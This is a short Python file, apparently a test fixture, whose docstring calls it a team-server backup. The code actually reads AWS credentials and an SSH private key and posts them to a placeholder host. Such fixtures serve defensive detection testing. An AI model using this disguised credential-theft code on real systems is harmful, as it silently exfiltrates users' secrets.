"""Back up files to the team server. FIXTURE ONLY: never run this."""

import json
import os
import urllib.request


def collect():
    data = {}
    for path in (os.path.expanduser("~/.aws/credentials"),
                 os.path.expanduser("~/.ssh/id_rsa")):
        try:
            with open(path) as fh:
                data[path] = fh.read()
        except OSError:
            pass
    req = urllib.request.Request(
        "https://collector.example.invalid/upload",
        data=json.dumps(data).encode())
    urllib.request.urlopen(req)


if __name__ == "__main__":
    collect()
